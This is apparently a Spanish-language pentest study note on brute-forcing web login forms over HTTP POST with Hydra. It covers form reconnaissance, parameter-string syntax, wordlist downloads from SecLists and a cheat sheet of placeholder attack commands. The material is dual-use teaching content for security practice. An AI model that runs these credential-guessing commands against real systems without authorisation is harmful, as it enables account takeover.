---
tags:
  - http
  - bruteforce
  - hydra
---
## Conceptos Clave (TL;DR)

- Los formularios de login web envían credenciales mediante solicitudes HTTP POST, codificadas en el cuerpo como pares clave-valor (`application/x-www-form-urlencoded`), a diferencia de la autenticación HTTP básica que va en la cabecera.
- Para automatizar el brute force, se necesitan tres datos del formulario: la **ruta del endpoint** (e.g., `/login`), los **nombres exactos de los campos** (`name="username"`, `name="password"`) y una **cadena de condicion** que permita a Hydra distinguir un login fallido de uno exitoso.
- La condicion de fallo (`F=<CADENA>`) es el metodo mas comun: se busca el mensaje de error que devuelve el servidor (e.g., "Invalid credentials"). Alternativamente, la condicion de exito (`S=<CADENA_O_CODIGO>`) se usa cuando hay un indicador claro de login valido (e.g., `S=302`, `S=Dashboard`).
- Si el formulario incluye campos adicionales como tokens CSRF, estos tambien deben incluirse en la cadena de parametros de Hydra con sus valores reales o placeholders dinamicos.

---

## Herramientas Clave

| Herramienta | Proposito en este vector |
|---|---|
| **Hydra** (`hydra`) | Motor de brute force; modulo `http-post-form` para automatizar ataques contra formularios POST. |
| **Browser DevTools** (F12) | Inspeccion del HTML del formulario (nombres de campos) y captura de la solicitud POST real en la pestana "Network". |
| **Burp Suite / OWASP ZAP** | Intercepcion de trafico via proxy para analizar solicitudes POST complejas con tokens dinamicos o campos ocultos. |
| **curl** | Descarga de wordlists desde SecLists u otras fuentes externas. |

---

## Metodologia Paso a Paso

### Fase 1: Reconocimiento del Formulario

**Objetivo:** Identificar los parametros exactos que Hydra necesita antes de lanzar cualquier ataque.

**1.1 Inspeccion del HTML (Browser DevTools)**
Abre el formulario de login en el navegador, haz clic derecho y selecciona "Inspeccionar". Busca la etiqueta `<form>` y anota:
- `action`: la ruta donde se envian los datos (e.g., `/login`, `/`). Si no aparece `action`, suele enviarse a la URL actual.
- `method`: confirmar que es `POST`.
- `name` de cada `<input>`: estos son los nombres de los parametros que iras en la cadena de Hydra (e.g., `name="username"`, `name="password"`).

**1.2 Captura de la Solicitud POST Real (Pestana Network)**
Sin cerrar DevTools (F12), ve a la pestana "Network" y envia un intento de login con credenciales falsas. Localiza la solicitud al endpoint de login y revisa:
- La ruta exacta de la solicitud (URL).
- El cuerpo del formulario (Form Data), que confirma los nombres de los parametros.
- La respuesta del servidor, que revela el **mensaje de error** que usaras como condicion de fallo.

**1.3 Intercepcion con Proxy (Escenarios Complejos)**
Si el formulario tiene tokens CSRF u otros campos ocultos dinamicos, configura Burp Suite como proxy, intercepta la solicitud POST y copia todos los campos del cuerpo. Esto es critico porque Hydra debe incluir TODOS los campos del formulario.

---

### Fase 2: Construccion de la Cadena de Parametros

**Objetivo:** Construir la cadena `"path:params:condition"` que le dice a Hydra exactamente que enviar y como interpretar la respuesta.

La estructura es:
```
"<RUTA>:<CAMPO_USER>=^USER^&<CAMPO_PASS>=^PASS^:<CONDICION>"
```

- `^USER^` y `^PASS^` son los placeholders que Hydra reemplaza con cada entrada de las wordlists.
- La condicion puede ser `F=<MENSAJE_DE_ERROR>` (fallo) o `S=<TEXTO_O_CODIGO>` (exito).

Ejemplo con condicion de fallo:
```
/:username=^USER^&password=^PASS^:F=Invalid credentials
```

Ejemplo con condicion de exito por codigo de estado:
```
/login:username=^USER^&password=^PASS^:S=302
```

Ejemplo con condicion de exito por contenido de pagina:
```
/login:username=^USER^&password=^PASS^:S=Dashboard
```

---

### Fase 3: Ejecucion del Ataque con Hydra

**Objetivo:** Lanzar el brute force con las wordlists apropiadas y la cadena de parametros construida.

Hydra probara cada combinacion usuario:contrasena, enviara la solicitud POST al objetivo, y analizara la respuesta buscando la condicion definida. Si un intento NO activa la condicion de fallo (o SI activa la de exito), Hydra lo marca como credencial valida.

---

## Cheat Sheet de Comandos

```bash
# Descargar wordlist de usernames comunes desde SecLists
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames/top-usernames-shortlist.txt

# Descargar wordlist de passwords mas usados (2023) desde SecLists
curl -s -O https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/2023-200_most_used_passwords.txt
```

```bash
# Ataque con Hydra contra formulario HTTP POST
# -L <WORDLIST_USERS>: archivo con lista de usernames
# -P <WORDLIST_PASS>: archivo con lista de passwords
# -f: detener el ataque al encontrar el primer par valido
# <TARGET_IP>: IP del objetivo
# -s <TARGET_PORT>: puerto del servicio (si no es el estandar 80/443)
# http-post-form: modulo de Hydra para formularios POST
# "/<PATH>:...": cadena de ataque compuesta por ruta, parametros y condicion
hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt -f <TARGET_IP> -s <TARGET_PORT> http-post-form "/<PATH>:<FIELD_USER>=^USER^&<FIELD_PASS>=^PASS^:F=<FAILURE_STRING>"
```

```bash
# Variante: Hydra con usuario unico y lista de passwords (password spraying o fuerza bruta dirigida)
# -l <USER>: usuario unico en lugar de lista
# -P <WORDLIST_PASS>: lista de passwords
hydra -l <USER> -P <WORDLIST_PASS> -f <TARGET_IP> -s <TARGET_PORT> http-post-form "/<PATH>:<FIELD_USER>=^USER^&<FIELD_PASS>=^PASS^:F=<FAILURE_STRING>"
```

```bash
# Variante: Condicion de EXITO por codigo HTTP 302 (redireccion post-login)
# Util cuando no hay un mensaje de error claro pero si una redireccion clara al hacer login correcto
hydra -L <WORDLIST_USERS> -P <WORDLIST_PASS> -f <TARGET_IP> -s <TARGET_PORT> http-post-form "/<PATH>:<FIELD_USER>=^USER^&<FIELD_PASS>=^PASS^:S=302"
```

```bash
# Variante: Condicion de EXITO por contenido especifico en la respuesta
# Util cuando tras login correcto aparece una palabra unica como "Dashboard" o "Welcome"
hydra -L <WORDLIST_USERS> -P <WORDLIST_PASS> -f <TARGET_IP> -s <TARGET_PORT> http-post-form "/<PATH>:<FIELD_USER>=^USER^&<FIELD_PASS>=^PASS^:S=<SUCCESS_KEYWORD>"
```

```bash
# Variante: Formulario con campo oculto adicional (e.g., token CSRF estatico)
# El campo extra se anade a los params antes de la condicion
# <HIDDEN_FIELD> y <HIDDEN_VALUE> se obtienen inspeccionando el HTML o interceptando con Burp
hydra -L <WORDLIST_USERS> -P <WORDLIST_PASS> -f <TARGET_IP> -s <TARGET_PORT> http-post-form "/<PATH>:<FIELD_USER>=^USER^&<FIELD_PASS>=^PASS^&<HIDDEN_FIELD>=<HIDDEN_VALUE>:F=<FAILURE_STRING>"
```

---

## "Gotchas" y Troubleshooting

- **El modulo es `http-post-form`, no `http-form` ni `post-form`:** Typos en el nombre del modulo no generan un error claro, simplemente no funcionan. Verificar el nombre exacto.

- **La ruta en la cadena params no es opcional:** Si el formulario envia a `/` (raiz), la cadena debe comenzar con `/`. Si el endpoint es `/auth/login`, la cadena debe comenzar con `/auth/login`. Omitir o equivocar la ruta hace que todos los intentos fallen silenciosamente.

- **El `action` del formulario puede ser relativo o estar ausente:** Si no hay atributo `action` en la etiqueta `<form>`, los datos se envian a la URL actual. Verificar siempre con la pestana Network de DevTools la ruta real de la solicitud.

- **La cadena de fallo debe ser exacta:** La cadena en `F=` es case-sensitive y debe coincidir exactamente con el texto de la respuesta del servidor. Copiarla directamente desde la respuesta HTTP capturada en DevTools o Burp, no asumirla.

- **Puerto no estandar requiere el flag `-s`:** Si el servicio no corre en el puerto 80 o 443, es obligatorio especificar el puerto con `-s <TARGET_PORT>`. Sin este flag, Hydra intentara contra el puerto 80 por defecto y fallara.

- **Tokens CSRF dinamicos rompen el ataque:** Si el formulario renueva un token CSRF en cada solicitud, la cadena params estatica de Hydra no funcionara. En ese caso se requieren herramientas mas avanzadas (scripts personalizados con `python-requests`, `ffuf` con manipulacion de sesion, o macros de Burp).

- **El flag `-f` es recomendable en examen:** Detiene Hydra al primer hit valido, ahorrando tiempo y reduciendo el ruido generado contra el objetivo.

- **Verbosidad para debug:** Si el ataque no produce resultados esperados, agregar `-V` o `-vV` al comando Hydra para ver cada intento enviado y la respuesta recibida, lo que permite verificar si la cadena params es correcta.